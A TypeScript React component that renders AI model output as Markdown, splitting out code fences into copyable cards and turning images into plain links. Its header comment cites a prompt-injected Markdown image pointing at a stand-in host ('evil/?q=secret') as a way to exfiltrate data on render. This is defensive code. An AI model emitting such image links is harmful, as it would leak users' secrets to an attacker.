"use client";
// Renders model output as Markdown: prose through marked + the allowlist sanitiser (_text/sanitize), code fences as
// cards with a language label and Copy. Remote images in model output are never loaded (a prompt-injected
// ![](https://evil/?q=secret) would leak data the moment it renders): they become plain links.
import { memo, useEffect, useState } from "react";
import { cn } from "@/lib/utils";
import { CopyButton, type Common } from "../kit";
import { renderMarkdown } from "../_text/md";

export type Segment = { kind: "text"; text: string } | { kind: "code"; lang: string; code: string; open: boolean };

/** Splits Markdown into prose and fenced code blocks (an unclosed fence, e.g. mid-stream, runs to the end). */
export function splitFences(src: string): Segment[] {
  const out: Segment[] = [];
  const lines = src.split("\n");
  let text: string[] = [];
  let code: string[] | null = null;
  let fence = "";
  let lang = "";
  for (const line of lines) {
    if (code) {
      const m = /^\s{0,3}(`{3,}|~{3,})\s*$/.exec(line);
      if (m && m[1][0] === fence[0] && m[1].length >= fence.length) {
        out.push({ kind: "code", lang, code: code.join("\n"), open: false });
        code = null;
      } else code.push(line);
      continue;
    }
    const m = /^\s{0,3}(`{3,}|~{3,})\s*([\w+#.-]*)/.exec(line);
    if (m) {
      if (text.length) out.push({ kind: "text", text: text.join("\n") });
      text = [];
      fence = m[1];
      lang = m[2] || "";
      code = [];
    } else text.push(line);
  }
  if (code) out.push({ kind: "code", lang, code: code.join("\n"), open: true });
  else if (text.join("").trim()) out.push({ kind: "text", text: text.join("\n") });
  return out;
}

/** Turns <img> into links so nothing remote loads; returns safe HTML. */
export function neuterImages(html: string): string {
  if (!/<img\b/i.test(html)) return html;
  const doc = new DOMParser().parseFromString(`<body>${html}`, "text/html");
  doc.body.querySelectorAll("img").forEach((img) => {
    const src = img.getAttribute("src") ?? "";
    const a = doc.createElement("a");
    a.textContent = `[${img.getAttribute("alt") || "image"}]`;
    if (/^https?:/i.test(src)) {
      a.setAttribute("href", src);
      a.setAttribute("target", "_blank");
      a.setAttribute("rel", "noopener noreferrer nofollow");
    }
    img.replaceWith(a);
  });
  return doc.body.innerHTML;
}

const Prose = memo(function Prose({ text }: { text: string }) {
  const [html, setHtml] = useState("");
  useEffect(() => {
    let live = true;
    renderMarkdown(text, { newTab: true, anchors: false, breaks: true }).then((h) => live && setHtml(neuterImages(h)));
    return () => {
      live = false;
    };
  }, [text]);
  return (
    <div
      dir="auto"
      className="ai-md min-w-0 break-words text-[15px] leading-7 text-text-primary [&_a]:text-brand-primary [&_a]:underline [&_blockquote]:border-s-4 [&_blockquote]:border-border [&_blockquote]:ps-3 [&_blockquote]:text-text-secondary [&_code]:rounded [&_code]:bg-surface-section [&_code]:px-1 [&_code]:py-0.5 [&_code]:font-mono [&_code]:text-[0.9em] [&_h1]:mt-4 [&_h1]:text-xl [&_h1]:font-semibold [&_h2]:mt-4 [&_h2]:text-lg [&_h2]:font-semibold [&_h3]:mt-3 [&_h3]:font-semibold [&_hr]:my-4 [&_hr]:border-border [&_li]:my-0.5 [&_ol]:list-decimal [&_ol]:ps-6 [&_p]:my-2 [&_table]:my-3 [&_table]:block [&_table]:overflow-x-auto [&_td]:border [&_td]:border-border [&_td]:px-2 [&_td]:py-1 [&_th]:border [&_th]:border-border [&_th]:px-2 [&_th]:py-1 [&_ul]:list-disc [&_ul]:ps-6"
      // Sanitised by renderMarkdown (allowlist) and neuterImages; never raw model output.
      dangerouslySetInnerHTML={{ __html: html }}
    />
  );
});

export function CodeCard({ lang, code, c, label }: { lang: string; code: string; c: Common; label?: string }) {
  return (
    <div className="my-2 overflow-hidden rounded-xl border border-border bg-surface-section" dir="ltr">
      <div className="flex items-center justify-between gap-2 border-b border-border px-3 py-1.5">
        <span className="font-mono text-xs text-text-tertiary">{lang || label || "code"}</span>
        <CopyButton text={code} c={c} variant="ghost" />
      </div>
      <pre className="max-h-[32rem] overflow-auto px-3 py-2.5 text-[13px] leading-6">
        <code className="font-mono text-text-primary">{code}</code>
      </pre>
    </div>
  );
}

/** Model output as Markdown with code cards. */
export function Markdown({ text, c, className }: { text: string; c: Common; className?: string }) {
  const segs = splitFences(text);
  return (
    <div className={cn("min-w-0", className)}>
      {segs.map((s, i) => (s.kind === "code" ? <CodeCard key={i} lang={s.lang} code={s.code} c={c} /> : <Prose key={i} text={s.text} />))}
    </div>
  );
}
